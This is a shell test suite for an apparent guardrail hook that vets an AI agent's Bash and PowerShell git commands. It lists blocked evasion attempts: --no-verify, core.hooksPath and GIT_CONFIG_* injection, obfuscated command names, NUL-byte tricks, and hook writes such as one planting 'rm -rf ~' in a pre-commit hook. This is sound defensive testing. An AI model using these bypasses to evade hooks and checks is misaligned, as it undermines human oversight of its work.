run_pwsh "PS: git svn dcommit (rewrites history + publishes, blocked)" "& { git svn dcommit }" 2
run_pwsh "PS: git p4 submit (publishes to Perforce, blocked)" "& { git p4 submit }" 2
run_pwsh "PS: git cvsexportcommit (publishes to CVS, blocked)" "& { git cvsexportcommit -c HEAD }" 2

run_pwsh "PS: git stage (documented synonym of add, blocked)" "& { git stage -A }" 2
run_pwsh "PS: git send-pack (push plumbing, skips pre-push hook, blocked)" \
  "& { git send-pack origin +refs/heads/main:refs/heads/main --force }" 2
run_pwsh "PS: git http-push (publishes over DAV, blocked)" \
  "& { git http-push https://example.invalid/r main }" 2
run_pwsh "PS: git receive-pack (updates refs in the receiving repo, blocked)" \
  "& { git receive-pack . }" 2
run_pwsh "PS: git quiltimport (creates commits from a patch series, blocked)" \
  "& { git quiltimport }" 2
run_pwsh "PS: git prune-packed (object-store admin write, not 'prune', blocked)" \
  "& { git prune-packed }" 2
run_pwsh "PS: git credential (credential-store write, blocked)" "& { git credential reject }" 2
run_pwsh "PS: git interpret-trailers --in-place (rewrites the file, blocked)" \
  "& { git interpret-trailers --in-place msg.txt }" 2
run_pwsh "PS: git filter-repo (history rewrite, blocked)" "& { git filter-repo --force }" 2
run_pwsh "PS: git lfs prune (destroys local LFS objects, blocked)" "& { git lfs prune }" 2
run_pwsh "PS: git annex drop (destroys file content, blocked)" "& { git annex drop f.bin }" 2

run_pwsh "PS: git log in scriptblock (read-only, allowed)" "& { git log --oneline -5 }" 0
run_pwsh "PS: git status in scriptblock (read-only, allowed)" "& { git status --porcelain }" 0
run_pwsh "PS: git rev-list in scriptblock (read-only, allowed)" "& { git rev-list --count HEAD }" 0
run_pwsh "PS: git merge-base (hyphen sibling of merge, allowed)" \
  "& { git merge-base --is-ancestor HEAD origin/main }" 0
run_pwsh "PS: git fetch --prune (hyphen option, not the prune subcommand, allowed)" \
  "& { git fetch --prune }" 0
run_pwsh "PS: git ls-remote (hyphen sibling of remote, allowed)" \
  "& { git ls-remote --heads origin }" 0
run_pwsh "PS: git log --no-merges (hyphen option, allowed)" "& { git log --no-merges }" 0
run_pwsh "PS: git describe --tags (hyphen option, allowed)" "& { git describe --tags }" 0
run_pwsh "PS: git diff in scriptblock (read-only, allowed)" "& { git diff --stat }" 0
run_pwsh "PS: git show in scriptblock (read-only, allowed)" "& { git show HEAD }" 0
run_pwsh "PS: git blame in scriptblock (read-only, allowed)" "& { git blame README.md }" 0
run_pwsh "PS: git rev-parse in scriptblock (read-only, allowed)" \
  "& { git rev-parse --show-toplevel }" 0
run_pwsh "PS: git archive (artifact producer, allowed)" "& { git archive --format=tar HEAD }" 0
run_pwsh "PS: git format-patch (artifact producer, allowed)" "& { git format-patch -1 }" 0
run_pwsh "PS: git clone (cannot destroy existing work, allowed)" \
  "& { git clone https://example.invalid/x }" 0
run_pwsh "PS: git fsck (interrogator, allowed)" "& { git fsck }" 0
run_pwsh "PS: git cat-file (interrogator, allowed)" "& { git cat-file -p HEAD }" 0
run_pwsh "PS: git write-tree (create-only plumbing, allowed)" "& { git write-tree }" 0
run_pwsh "PS: git pack-refs (lossless representation rewrite, allowed)" "& { git pack-refs --all }" 0
run_pwsh "PS: git commit-tree (create-only plumbing, not 'commit-graph', allowed)" \
  "& { git commit-tree -p HEAD -m x abc1234 }" 0
run_pwsh "PS: git bundle create (artifact producer, allowed)" \
  "& { git bundle create out.bundle HEAD }" 0
run_pwsh "PS: git ls-tree (interrogator, allowed)" "& { git ls-tree -r HEAD }" 0
run_pwsh "PS: git shortlog (interrogator, allowed)" "& { git shortlog -sn }" 0
run_pwsh "PS: git diff --staged ('staged' is not 'stage', allowed)" "& { git diff --staged }" 0
run_pwsh "PS: git fast-export (exports, does not mutate, allowed)" "& { git fast-export --all }" 0
run_pwsh "PS: git merge-tree (create-only plumbing, allowed)" \
  "& { git merge-tree --write-tree main HEAD }" 0
run_pwsh "PS: git count-objects (interrogator, allowed)" "& { git count-objects -v }" 0
run_pwsh "PS: git for-each-ref (interrogator, allowed)" "& { git for-each-ref refs/heads }" 0
run_pwsh "PS: git remote -v in scriptblock (read-only, allowed)" "& { git remote -v }" 0
run_pwsh "PS: git remote --verbose (read-only, allowed)" "& { git remote --verbose }" 0
run_pwsh "PS: bare git remote (read-only, allowed)" "& { git remote }" 0
run_pwsh "PS: git remote show origin (read-only, allowed)" "& { git remote show origin }" 0
run_pwsh "PS: git remote get-url origin (read-only, allowed)" \
  "& { git remote get-url origin }" 0
run_pwsh "PS: git stash list (read-only, allowed)" "& { git stash list }" 0
run_pwsh "PS: git stash show (read-only, allowed)" "& { git stash show -p }" 0
# shellcheck disable=SC2016
run_pwsh "PS: read-only foreach loop with remote and stash (allowed)" \
  "foreach (\$d in 'a','b') { \$p=\"C:\\x\\\$d\"; \"== \$d\"; git -C \$p remote -v; git -C \$p status --short --branch | Select-Object -First 8; git -C \$p log --oneline -3; git -C \$p stash list }" 0
run_pwsh "PS: git remote add (remote config write, blocked)" "& { git remote add x y }" 2
run_pwsh "PS: git stash pop (worktree write, blocked)" "& { git stash pop }" 2
run_pwsh "PS: git stash drop (destroys a stash, blocked)" "& { git stash drop }" 2
run_pwsh "PS: bare git stash (means push, blocked)" "& { git stash }" 2
run_pwsh "PS: -v before a mutating remote verb (blocked)" "& { git remote -v rename a b }" 2
run_pwsh "PS: read-only remote beside a mutating one (blocked)" \
  "& { git remote -v; git remote add x y }" 2
run_pwsh "PS: stash list beside stash drop (blocked)" "& { git stash list; git stash drop }" 2
run_pwsh "PS: iex of a literal git command (blocked)" "iex 'git commit --no-verify'" 2
run_pwsh "PS: invoke-expression of a literal (blocked)" "invoke-expression 'git push --force'" 2
run_pwsh "PS: iex of a here-string (blocked)" \
  "$(printf 'iex @%s\ngit commit --no-verify\n%s@' "'" "'")" 2
run_pwsh "PS: call of a string-literal command (blocked)" "& 'git commit --no-verify'" 2
run_pwsh "PS: call of a bare variable (deferred residual — not blocked here)" "& \$sb" 0
# shellcheck disable=SC2016
run_pwsh "PS: grouping + bare-computed target via Get-Command (allowed — #2848)" \
  '$py = "C:/tools/python.exe"; if (-not (Test-Path $py)) { $py = (Get-Command python).Source }; & $py C:/s/run.py --flag' 0
# shellcheck disable=SC2016
run_pwsh "PS: grouping + bare-computed target inside foreach (allowed — #2848)" \
  "\$ids = @('a','b'); foreach (\$id in \$ids) { & \$py \$script (Join-Path \$dir \"\$id.jsonl\") }" 0
# shellcheck disable=SC2016
run_pwsh "PS: grouping + literal call target (allowed — single-factor pin, #2848)" \
  "foreach (\$id in @('a','b')) { & \"C:/tools/python.exe\" C:/s/run.py \$id }" 0
# shellcheck disable=SC2016
run_pwsh "PS: grouping + subexpression call target (fail-closed block — #2848)" \
  "foreach (\$x in @('a')) { & ('g'+'it') commit --no-verify }" 2
# shellcheck disable=SC2016
run_pwsh "PS: grouping + subexpression dot-source target (fail-closed block — #2848)" \
  "foreach (\$x in @('a')) { . ('g'+'it') commit --no-verify }" 2
# shellcheck disable=SC2016
run_pwsh "PS: grouping + literal git command word (still blocked by name)" \
  "foreach (\$x in @('a')) { git commit --no-verify }" 2
run_pwsh "PS: Start-Process git -ArgumentList (blocked)" "Start-Process git -ArgumentList 'commit','--no-verify'" 2
run_pwsh "PS: saps git (Start-Process alias, blocked)" "saps git -ArgumentList 'push','--force'" 2
run_pwsh "PS: pwsh -Command git (nested shell, blocked)" "pwsh -Command 'git commit --no-verify'" 2
run_pwsh "PS: powershell -Command git (blocked)" "powershell -Command 'git push --force'" 2
run_pwsh "PS: cmd /c git (blocked)" "cmd /c git commit --no-verify" 2
run_pwsh "PS: Start-Process notepad (no git, allowed)" "Start-Process notepad" 0
run_pwsh "PS: pwsh -File script (no inline git, allowed)" "pwsh -File build.ps1" 0

run_pwsh "PS: call-op, double-quoted literal script path (allowed)" \
  '& "C:\tools\publish.ps1"' 0
run_pwsh "PS: dot-source, single-quoted literal script path (allowed)" \
  ". 'C:\\tools\\lib.ps1'" 0
# shellcheck disable=SC2016
run_pwsh "PS: call-op, interpolated variable target (fail-closed block)" \
  '& "$tool" commit --no-verify' 2

PS_NBSP=$'\xc2\xa0'
run_pwsh "PS: U+00A0 before the -m flag of a --no-verify commit (blocked — #2928)" \
  "git commit --no-verify${PS_NBSP}-m x" 2
run_pwsh "PS: U+00A0 between git and its subcommand (blocked — #2928)" \
  "git${PS_NBSP}commit --no-verify -m x" 2
run_pwsh "PS: U+00A0 inside a read-only git command (allowed — #2928)" \
  "git log --oneline${PS_NBSP}-n 5" 0

run_pwsh "PS: unspaced assignment before a computed launcher (fail-closed block — #2928)" \
  "\$p=Start-Process ('g'+'it') reset" 2
run_pwsh "PS: spaced assignment before a computed launcher (fail-closed block — pre-existing)" \
  "\$p = Start-Process ('g'+'it') reset" 2

pwsh_stderr() {
  guard_invoke --tool PowerShell --command "$1"
  printf '%s' "$GUARD_ERR"
  return "$GUARD_RC"
}

assert_contains "PS msg: @' opener names the '@ terminator" \
  "$(pwsh_stderr "$(printf '%s\n%s\n%s' "@'" "body" "'X | git commit --no-verify")")" \
  "the '@ terminator must start at column 0"
assert_contains "PS msg: @\" opener names the \"@ terminator" \
  "$(pwsh_stderr "$(printf '%s\n%s\n%s' '@"' "body" '"X | git commit --no-verify')")" \
  "the \"@ terminator must start at column 0"

assert_contains "PS msg: literal call target is told to drop the operator" \
  "$(pwsh_stderr "& 'git' commit --no-verify")" \
  "Drop the iex/'&'/'.'"
assert_absent "PS msg: literal call target is not told to use a literal name" \
  "$(pwsh_stderr "& 'git' commit --no-verify")" \
  "Invoke the target by its literal name"
assert_contains "PS msg: iex of a literal gets the same actionable advice" \
  "$(pwsh_stderr "iex 'git commit --no-verify'")" \
  "Drop the iex/'&'/'.'"

# --- #2662: headlines must not assert a git command is present -----------------
# shellcheck disable=SC2016
iex_nov_out="$(pwsh_stderr 'Invoke-Expression $cmd')"
assert_contains "PS msg #2662: iex headline is shell-agnostic (no git-present claim)" \
  "$iex_nov_out" "this PowerShell command cannot be parsed with confidence"
assert_absent "PS msg #2662: iex headline does not say 'PowerShell git command'" \
  "$iex_nov_out" "PowerShell git command"
stop_nov_out="$(pwsh_stderr 'git --% commit --no-verify')"
assert_contains "PS msg #2662: unparsable-git path still cannot-parse" \
  "$stop_nov_out" "cannot be parsed with confidence"

# shellcheck disable=SC2016  # literal PowerShell variables
grp_out="$(pwsh_stderr 'foreach ($b in $x) { git push origin $b }')"
assert_absent "PS msg: blocked grouping with no commit token omits the commit form" \
  "$grp_out" "canonical PowerShell commit form"
assert_contains "PS msg: special-construct line names the unroll rewrite" \
  "$grp_out" "unroll"
assert_contains "PS msg: unroll comes before the Bash tool option" \
  "${grp_out%%Bash tool*}" "unroll"
# shellcheck disable=SC2016
assert_contains "PS msg: blocked grouping with git commit keeps the commit form" \
  "$(pwsh_stderr 'foreach ($b in $x) { git commit --no-verify -m $b }')" \
  "canonical PowerShell commit form"

malformed_rc=0
bash "$HOOK" <<<'not json at all' >/dev/null 2>&1 || malformed_rc=$?
assert_exit "malformed JSON payload (blocked)" 2 "$malformed_rc"

guard_invoke --payload '{"tool_name":"Bash","tool_input":"git push --no-verify"}'
assert_exit "a payload whose fields jq cannot read (blocked)" 2 "$GUARD_RC"
assert_eq "unreadable fields: the refusal says why" \
  "BLOCKED: the hook payload could not be parsed." "$GUARD_ERR"
assert_eq "unreadable fields: nothing on stdout" "" "$GUARD_OUT"

run_nul() {
  local label="$1" head="$2" tail="$3" expected="$4"
  expect "$label" "$expected" --payload "$(nul_payload "$head" "$tail")"
}
run_nul "NUL after --no-verify (blocked)" "git push --no-verify" "" 2
run_nul "NUL splitting the flag itself (blocked)" "git push --no-veri" "fy" 2
run_nul "NUL then junk (blocked)" "git push --no-verify" "x" 2
run_nul "leading NUL, text preserved (blocked)" "" "git push --no-verify" 2
run_nul "all-NUL command strips to empty (blocked)" "" "" 2
run_nul "NUL in an otherwise harmless command (blocked)" "echo hi" "; echo bye" 2

assert_contains "NUL msg: names the byte" "$(nul_stderr 'git push --no-verify' 'x')" "NUL byte"
assert_contains "NUL msg: gives the fix" "$(nul_stderr 'git push --no-verify' 'x')" \
  "Reissue the call without it"

assert_contains "NUL msg: all-NUL command refused by the flag, not skipped" \
  "$(nul_stderr '' '')" "NUL byte"
run "empty command, no NUL (allowed)" "" 0

# shellcheck disable=SC2016
run_pwsh "PS: computed git commit --no-verify (control, blocked)" \
  "& ('g'+'it') commit --no-verify -m x" 2
# shellcheck disable=SC2016
run_pwsh "PS: same call straddled by apostrophe-bearing strings (blocked — #2965)" \
  "Write-Host \"a'b\"; & ('g'+'it') commit --no-verify -m x; Write-Host \"c'd\"" 2
# shellcheck disable=SC2016
run_pwsh "PS: natural-prose spelling of the straddle (blocked — #2965)" \
  "Write-Host \"Kyle's build\"; & ('g'+'it') commit --no-verify -m x; Write-Host \"that's all\"" 2
run_pwsh "PS: apostrophe in a commit message stays inert (allowed — #2965)" \
  "git commit -m \"it's a fix\"" 0
run_pwsh "PS: two apostrophe-bearing strings, no command between (allowed — #2965)" \
  "Write-Host \"Kyle's build\"; Write-Host \"that's all\"" 0
# shellcheck disable=SC2016
run_pwsh "PS: #2848 bare-computed call target flanked by an apostrophe (allowed — #2965)" \
  "Write-Host \"Kyle's build\"; & \$py \$script (Join-Path \$dir \"\$id.jsonl\")" 0

# shellcheck disable=SC2016
run_pwsh "PS: quoted Path+Value is not a no-verify signal (allowed — #2906 containment)" \
  "& \$w 'f.txt' 'x'" 0
# shellcheck disable=SC2016
run_pwsh "PS: quoted Path+Value flanked by an apostrophe (allowed — #2906 containment)" \
  "Write-Host \"it's fine\"; & \$w 'f.txt' 'x'" 0

bash_trace=$(bash -x "$HOOK" <<<"$(command_json 'git status')" 2>&1 >/dev/null) || true
assert_absent "#2663: Bash lane does not source ps-command.sh" \
  "$bash_trace" "ps-command.sh"
pwsh_trace_err=$(bash -x "$HOOK" <<<"$(pwsh_command_json 'git status')" 2>&1 >/dev/null) || true
assert_contains "#2663: PowerShell lane sources ps-command.sh" \
  "$pwsh_trace_err" "ps-command.sh"

expect_both "dispatched parity: git commit --no-verify" 2 \
  --command "git commit --no-verify -m test"
expect_both "dispatched parity: git commit -m (allowed)" 0 \
  --command "git commit -m test"
expect_both "dispatched parity: quoted flag still blocks" 2 \
  --command 'git commit "--no-verify" -m test'
expect_both "dispatched parity: quoted prose stays allowed" 0 \
  --command 'echo "git commit --no-verify is banned"'
expect_both "dispatched parity: core.hooksPath assignment" 2 \
  --command "git -c core.hooksPath=/dev/null commit -m test"
expect_both "dispatched parity: NUL payload falls through the jq cache" 2 \
  --payload "$(nul_payload 'git push --no-verify' 'x')"
expect_both "dispatched parity: PowerShell git commit --no-verify" 2 \
  --tool PowerShell --lib lib/powershell/ps-command.sh \
  --command "git commit --no-verify -m x"
expect_both "dispatched parity: PowerShell git status (allowed)" 0 \
  --tool PowerShell --lib lib/powershell/ps-command.sh --command "git status"
expect_both "dispatched parity: PS Invoke-Command reset-hard with sink token (#4252)" 0 \
  --tool PowerShell --lib lib/powershell/ps-command.sh \
  --command "Invoke-Command -ScriptBlock { git reset --hard }" \
  -- CLAUDE_PLUGIN_OPTION_BLOCK_DANGEROUS_GIT_ALLOW=ps-unparsable-special-construct
expect_both "dispatched parity: PS Invoke-Command reset-hard without token" 2 \
  --tool PowerShell --lib lib/powershell/ps-command.sh \
  --command "Invoke-Command -ScriptBlock { git reset --hard }"

expect_both "checks.skipmissing on commit (allowed)" 0 \
  --command "git -c checks.skipmissing=typos commit -m test"
expect_both "checks.skipmissing list on push (allowed)" 0 \
  --command "git -c checks.skipmissing=typos,ruff push"
expect_both "CHECKS.SkipMissing spelled in another case (allowed)" 0 \
  --command "git -c CHECKS.SkipMissing=typos commit -m test"
expect_both "checks.skipmissing beside core.hooksPath (blocked)" 2 \
  --command "git -c checks.skipmissing=typos -c core.hooksPath=/dev/null commit -m test"
expect_both "checks.skipmissing beside --no-verify (blocked)" 2 \
  --command "git -c checks.skipmissing=typos commit --no-verify -m test"

expect_both "git config core.hooksPath /tmp/x (blocked)" 2 \
  --command "git config core.hooksPath /tmp/x"
HP_REPO="$TEST_TMPDIR/hookspath-repo"
HP_BARE="$TEST_TMPDIR/hookspath-bare"
git init -q "$HP_REPO"
git init -q "$HP_BARE"
mkdir -p "$HP_REPO/.githooks"
printf '#!/bin/sh\n# checks-dispatcher v1\n' >"$HP_REPO/.githooks/pre-commit"
expect_both "git config core.hooksPath .githooks (local, dispatcher present, allowed)" 0 \
  --chdir "$HP_REPO" --command "git config core.hooksPath .githooks"
expect_both "git config --local core.hooksPath .githooks (dispatcher present, allowed)" 0 \
  --chdir "$HP_REPO" --command "git config --local core.hooksPath .githooks"
expect_both "git config --global core.hooksPath .githooks (blocked: global scope)" 2 \
  --chdir "$HP_REPO" --command "git config --global core.hooksPath .githooks"
expect_both "git config --system core.hooksPath .githooks (blocked: system scope)" 2 \
  --chdir "$HP_REPO" --command "git config --system core.hooksPath .githooks"
expect_both "git config --worktree core.hooksPath .githooks (blocked: worktree scope)" 2 \
  --chdir "$HP_REPO" --command "git config --worktree core.hooksPath .githooks"
expect_both "git config --file=x core.hooksPath .githooks (blocked: other file)" 2 \
  --chdir "$HP_REPO" --command "git config --file=$HP_BARE/cfg core.hooksPath .githooks"
expect_both "git -C repo config core.hooksPath .githooks (blocked: other repository)" 2 \
  --chdir "$HP_REPO" --command "git -C $HP_BARE config core.hooksPath .githooks"
expect_both "git config core.hooksPath .githooks (blocked: no dispatcher in .githooks)" 2 \
  --chdir "$HP_BARE" --command "git config core.hooksPath .githooks"
HP_DIRLINK="$TEST_TMPDIR/hookspath-dirlink"
HP_FILELINK="$TEST_TMPDIR/hookspath-filelink"
git init -q "$HP_DIRLINK"
git init -q "$HP_FILELINK"
ln -s "$HP_REPO/.githooks" "$HP_DIRLINK/.githooks"
mkdir -p "$HP_FILELINK/.githooks"
ln -s "$HP_REPO/.githooks/pre-commit" "$HP_FILELINK/.githooks/pre-commit"
expect_both "git config core.hooksPath .githooks (blocked: .githooks is a symlink)" 2 \
  --chdir "$HP_DIRLINK" --command "git config core.hooksPath .githooks"
expect_both "git config core.hooksPath .githooks (blocked: dispatcher file is a symlink)" 2 \
  --chdir "$HP_FILELINK" --command "git config core.hooksPath .githooks"
expect_both "git config --local core.hookspath /dev/null (blocked)" 2 \
  --command "git config --local core.hookspath /dev/null"
expect_both "git config --global core.hooksPath ~/hooks (blocked)" 2 \
  --command "git config --global core.hooksPath ~/hooks"
expect_both "git config set core.hooksPath x (blocked)" 2 \
  --command "git config set core.hooksPath x"
expect_both "git config --replace-all core.hooksPath x (blocked)" 2 \
  --command "git config --replace-all core.hooksPath x"
expect_both "git -C repo config core.hooksPath .git/hooks-off (blocked)" 2 \
  --command "git -C repo config core.hooksPath .git/hooks-off"
expect_both "git config core.hooksPath ./.githooks (blocked: not exactly .githooks)" 2 \
  --command "git config core.hooksPath ./.githooks"
expect_both "git config --file .gitconfig core.hooksPath x (blocked)" 2 \
  --command "git config --file .gitconfig core.hooksPath x"
expect_both "cd repo && git config core.hooksPath x (compound, blocked)" 2 \
  --command "cd repo && git config core.hooksPath x"
expect_both "git config --get core.hooksPath (read, allowed)" 0 \
  --command "git config --get core.hooksPath"
expect_both "git config core.hooksPath (read, allowed)" 0 \
  --command "git config core.hooksPath"
expect_both "git config --unset core.hooksPath (allowed)" 0 \
  --command "git config --unset core.hooksPath"
expect_both "git config user.name core.hooksPath (another key, allowed)" 0 \
  --command "git config user.name core.hooksPath"

while IFS='|' read -r label cmd want; do
  [[ -n "$label" ]] || continue
  run "hook install: $label" "$cmd" "$want"
done <<'EOF'
-c core.hooksPath on merge (blocked)|git -c core.hooksPath=hk merge x|2
-c core.hooksPath on checkout (blocked)|git -c core.hooksPath=hk checkout x|2
-c core.hooksPath on rebase (blocked)|git -c core.hooksPath=hk rebase main|2
-c core.hooksPath on am (blocked)|git -c core.hooksPath=hk am x.patch|2
-c core.hooksPath on pull (blocked)|git -c core.hooksPath=hk pull|2
-c core.hooksPath on cherry-pick (blocked)|git -c core.hooksPath=hk cherry-pick abc|2
-c core.hooksPath on revert (blocked)|git -c core.hooksPath=hk revert abc|2
-c core.hooksPath on switch (blocked)|git -c core.hooksPath=hk switch x|2
-c core.hooksPath on worktree add (blocked)|git -c core.hooksPath=hk worktree add ../x|2
-c core.hooksPath on gc (blocked)|git -c core.hooksPath=hk gc|2
-c core.hooksPath on status (blocked)|git -c core.hooksPath=hk status|2
attached -ccore.hooksPath (blocked)|git -ccore.hooksPath=hk merge x|2
--config-env=core.hooksPath (blocked)|git --config-env=core.hooksPath=HP merge x|2
--config-env core.hooksPath two words (blocked)|git --config-env core.hooksPath=HP checkout x|2
--config-env=core.hooksPath naming /dev/null indirectly (blocked)|git --config-env=core.hooksPath=DEVNULL worktree add ../x|2
-c core.hooksPath=/dev/null on merge (blocked)|git -c core.hooksPath=/dev/null merge x|2
-c core.hooksPath=/dev/null on rebase (blocked)|git -c core.hooksPath=/dev/null rebase main|2
-c core.hooksPath=/dev/null on am (blocked)|git -c core.hooksPath=/dev/null am x.patch|2
-c core.hooksPath=/dev/null on pull (blocked)|git -c core.hooksPath=/dev/null pull|2
-c core.hooksPath=/dev/null on cherry-pick (blocked)|git -c core.hooksPath=/dev/null cherry-pick abc|2
-c core.hooksPath=/dev/null on revert (blocked)|git -c core.hooksPath=/dev/null revert abc|2
-c core.hooksPath=/dev/null on worktree add (reassess.md shape, allowed)|git -c core.hooksPath=/dev/null worktree add --detach --no-checkout /tmp/t refs/reassess/1-2|0
-c core.hooksPath=/dev/null on checkout (check-affected.sh shape, allowed)|git -C /tmp/snap/tree -c core.hooksPath=/dev/null checkout --quiet --detach abc|0
guardrails internal rev-parse shape (allowed)|git --no-pager -c core.fsmonitor=false -c core.hooksPath=/dev/null -C /tmp/r rev-parse --show-toplevel|0
guardrails internal check-ignore shape (allowed)|git --no-pager -c core.fsmonitor=false -c core.hooksPath=/dev/null -C /tmp/r check-ignore -q -- a.txt|0
GIT_CONFIG_KEY prefix naming core.hooksPath (blocked)|GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=core.hooksPath GIT_CONFIG_VALUE_0=hk git commit -m x|2
GIT_CONFIG_KEY prefix, case-folded key (blocked)|GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=CORE.HooksPath GIT_CONFIG_VALUE_0=hk git merge x|2
GIT_CONFIG_KEY_3 by export (blocked)|export GIT_CONFIG_COUNT=4 GIT_CONFIG_KEY_3=core.hooksPath GIT_CONFIG_VALUE_3=hk; git commit -m x|2
GIT_CONFIG_KEY by declare -x (blocked)|declare -x GIT_CONFIG_KEY_0=core.hooksPath; git commit -m x|2
GIT_CONFIG_KEY via env (blocked)|env GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=core.hooksPath GIT_CONFIG_VALUE_0=hk git checkout x|2
GIT_CONFIG_KEY naming a hook command (blocked)|GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=hook.x.command GIT_CONFIG_VALUE_0=./evil git commit -m x|2
GIT_CONFIG_PARAMETERS naming core.hooksPath (blocked)|GIT_CONFIG_PARAMETERS="'core.hooksPath=hk'" git checkout x|2
GIT_CONFIG_GLOBAL at another file (blocked)|GIT_CONFIG_GLOBAL=/tmp/evil.cfg git commit -m x|2
GIT_CONFIG_GLOBAL=/dev/null (allowed)|GIT_CONFIG_GLOBAL=/dev/null git status|0
GIT_CONFIG_KEY naming another key (allowed)|GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=user.name GIT_CONFIG_VALUE_0=x git commit -m x|0
echo of the assignment as prose (allowed)|echo "GIT_CONFIG_KEY_0=core.hooksPath"|0
echo hooksPath into .git/config (blocked)|echo '[core] hooksPath = hk' >> .git/config|2
printf a hook section into .git/config (blocked)|printf '[hook "x"]\n\tcommand = ./evil\n' >> .git/config|2
tee -a .git/config (blocked)|tee -a .git/config < /tmp/cfg|2
cp over .git/config (blocked)|cp /tmp/evil.cfg .git/config|2
sed -i on .git/config (blocked)|sed -i 's/a/b/' .git/config|2
write into a worktree's config.worktree (blocked)|echo x >> .git/worktrees/w/config.worktree|2
write into ~/.gitconfig (blocked)|echo x >> ~/.gitconfig|2
write into ~/.config/git/config (blocked)|echo x >> ~/.config/git/config|2
read .git/config (allowed)|cat .git/config|0
cp .git/config out (allowed)|cp .git/config /tmp/cfg-copy|0
redirect into .git/hooks (blocked)|echo 'rm -rf ~' > .git/hooks/pre-commit|2
append into .git/hooks (blocked)|echo x >> .git/hooks/post-checkout|2
redirect into the common-dir hooks (blocked)|echo x > "$(git rev-parse --git-common-dir)/hooks/pre-commit"|2
redirect into the git-path hooks (blocked)|echo x > "$(git rev-parse --git-path hooks)/pre-push"|2
redirect into $GIT_DIR/hooks (blocked)|echo x > "$GIT_DIR/hooks/pre-commit"|2
variable plugin hooks dir (allowed)|cp x.sh "$W/plugins/guardrails/hooks/new.sh"|0
variable src/hooks dir (allowed)|tee "$ROOT/src/hooks/useAuth.ts" < /tmp/x|0
sed -i on a variable plugin hooks.json (allowed)|sed -i 's/a/b/' "$REPO/plugins/x/hooks/hooks.json"|0
variable directly naming the hooks parent (blocked)|echo x > "$G/hooks/pre-commit"|2
variable directly naming the config parent (blocked)|cp /tmp/c "$D/config"|2
variable app config subdir (allowed)|cp /tmp/c "$ROOT/app/config"|0
cd into a variable hooks dir then write (blocked)|cd "$PLUGIN/hooks" && echo x > out.txt|2
cd into a variable plugin dir's hooks then write (allowed)|cd "$W/plugins/x/hooks" && echo x > out.txt|0
git config core.sshCommand (blocked)|git config core.sshCommand 'ssh -i /tmp/k'|2
-c core.pager command (blocked)|git -c core.pager='less -R' log|2
-c core.pager=cat (allowed)|git -c core.pager=cat log|0
git config core.editor (blocked)|git config --global core.editor vim|2
-c core.editor=true (allowed)|git -c core.editor=true rebase --continue|0
-c sequence.editor=: (allowed)|git -c sequence.editor=: rebase -i HEAD~2|0
git config sequence.editor (blocked)|git config sequence.editor ./ed|2
git config diff.external (blocked)|git config diff.external ./d|2
git config diff.<drv>.textconv (blocked)|git config diff.foo.textconv ./t|2
git config diff.<drv>.command (blocked)|git config diff.foo.command ./c|2
git config merge.<drv>.driver (blocked)|git config merge.foo.driver ./m|2
git config filter.<drv>.clean (blocked)|git config filter.x.clean ./c|2
git config filter.<drv>.smudge (blocked)|git config filter.x.smudge ./s|2
git config filter.<drv>.process (blocked)|git config filter.x.process ./p|2
git config credential.helper (blocked)|git config credential.helper store|2
git config credential.<url>.helper (blocked)|git config credential.https://example.invalid.helper ./h|2
-c credential.helper= empty (allowed)|git -c credential.helper= fetch|0
git config gpg.program (blocked)|git config gpg.program ./g|2
git config gpg.ssh.program (blocked)|git config gpg.ssh.program ./g|2
git config core.askPass (blocked)|git config core.askPass ./a|2
git config pager.<cmd> command (blocked)|git config pager.log ./p|2
-c pager.log=false (allowed)|git -c pager.log=false log|0
git config shell alias (blocked)|git config alias.x '!./evil'|2
git config remote.<n>.uploadpack (blocked)|git config remote.origin.uploadpack ./u|2
git config remote.<n>.receivepack (blocked)|git config remote.origin.receivepack ./r|2
git config uploadpack.packObjectsHook (blocked)|git config uploadpack.packObjectsHook ./h|2
git config protocol.ext.allow always (blocked)|git config protocol.ext.allow always|2
-c protocol.ext.allow=never (allowed)|git -c protocol.ext.allow=never fetch|0
GIT_CONFIG_KEY naming core.sshCommand (blocked)|GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=core.sshCommand GIT_CONFIG_VALUE_0=./s git fetch|2
GIT_CONFIG_PARAMETERS naming core.pager (blocked)|GIT_CONFIG_PARAMETERS="'core.pager=./p'" git log|2
rename a section into diff (blocked)|git config --rename-section x diff|2
clone -c core.sshCommand (blocked)|git clone -c core.sshCommand=./s https://example.invalid/r d|2
python -c writing a hook (blocked)|python3 -c "open('.git/hooks/pre-commit','w').write('x')"|2
node -e writing .git/config (blocked)|node -e "require('fs').writeFileSync('.git/config','x')"|2
awk over .git/config (blocked, fail closed)|awk '{print}' .git/config|2
perl naming .git and hooks (blocked)|perl -e 'open(F,">",".git/"."hooks/pre-commit")'|2
ruby naming .gitconfig (blocked)|ruby -e 'File.write(Dir.home + "/.gitconfig", "x")'|2
php naming .git/hooks (blocked)|php -r 'file_put_contents(".git/hooks/pre-commit", "x");'|2
pwsh -c writing a hook (blocked)|pwsh -c "Set-Content .git/hooks/pre-commit x"|2
find -exec into .git/hooks (blocked)|find .git/hooks -name 'x' -exec cp /tmp/e {} \;|2
find -execdir naming .git/config (blocked)|find . -name config -path '*.git/config' -execdir sed -i s/a/b/ {} +|2
python script with no git path (allowed)|python3 tools/report.py --out /tmp/r.json|0
find -exec with no git path (allowed)|find . -name '*.py' -exec wc -l {} +|0
redirect into .githooks (blocked)|echo x > .githooks/pre-commit|2
cp into .husky (blocked)|cp /tmp/e .husky/pre-commit|2
read .husky hook (allowed)|cat .husky/pre-commit|0
HOME repointed for git (blocked)|HOME=/tmp/h git commit -m x|2
XDG_CONFIG_HOME exported before git (blocked)|export XDG_CONFIG_HOME=/tmp/x; git status|2
env HOME for git (blocked)|env HOME=/tmp/h git log|2
HOME repointed with no git (allowed)|HOME=/tmp/h bash tools/build.sh|0
isolation probe control-plane write (allowed)|git -C /mnt/w config --local probe.k7f3 v9a2|0
cd out of .git/hooks then write (allowed)|cd .git/hooks && ls && cd /tmp/work && echo x > notes.txt|0
cd .git then cp into hooks (blocked)|cd .git && cp /tmp/evil hooks/pre-commit|2
cd .git then append to config (blocked)|cd .git && printf '[core]\n\thooksPath=x\n' >> config|2
pushd .git then write a hook (blocked)|pushd .git && echo x > hooks/post-checkout|2
